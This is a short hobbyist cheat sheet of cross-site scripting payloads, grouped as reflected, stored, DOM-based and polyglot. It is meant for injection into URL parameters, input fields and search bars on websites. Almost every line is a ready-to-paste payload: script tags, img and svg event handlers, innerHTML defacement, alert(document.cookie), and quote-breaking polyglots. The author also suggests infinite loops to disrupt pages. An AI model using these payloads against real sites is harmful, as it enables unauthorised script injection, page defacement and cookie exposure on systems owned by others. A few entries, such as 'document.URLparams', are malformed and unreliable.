//XSS payloads
//SOME MANUAL PAYLOADS THAT CAN BE INJECTED EVERYWHERE IN A WEBSITE MOSTLY IN URLs, HTML <input> AND SEARCH BARS

//REFLECTED XSS
//Using ?id=payload,?name=payload and of course the & instead of ? works fine 
<title><h1>HELLO</h1>#
<body><h1>HELLO</h1>#
><title<h1>HI</h1>#
><body><h1>HI</h1>#
#1
//If not looking for therse stuff in a URL use the <script></script>
//And if your are more advaced like me just do something like this
//javascript:document.write('HEYY_YOU'); <-IF INFLICTED CORRECTLY IN A URL WELL OK THOUGH USING CONCURRENTLY INFINITE LOOPS HASTA LA VISTA BABY

//STORED XSS
<img src=x onerror=alert(1)>
<img src/onerror=alert(1)>
<img src="" onerror=alert(1)>
<svg src=x onload=prompt('WHAT UP?')>
<svg src/onload=prompt('SUP')>
<svg src="" onload=prompt('HEYY')>

//Simple XSS
<script>alert(1)</script>
<script>window.alert(1)</script>
<script>prompt(1)</script>
><script>prompt(1)</script>

//DOM BASED
<script>document.body.innerHTML="<h1>XSS</h1>";</script>
><script>document.body.innerHTML="<h2 align=center>HEY YOU</h2>";</script>
<script>alert(document.cookie)</script>
<script>alert(document.URLparams)</script>
//You can always get creative using combinations and more stuff like textContent,querySelector,events with functions and more

//AND NOW THE MOST successful type of Cross-Site Scripting

//POLYGLOTS
/';alert(1)//
/`;alert(1)//
/";alert(1)//
/';prompt(1);//

//THESE ARE ONLY SOME OF THE EASY EXAMPLES
//COMBINATIONS ALWAYS WORK BETTER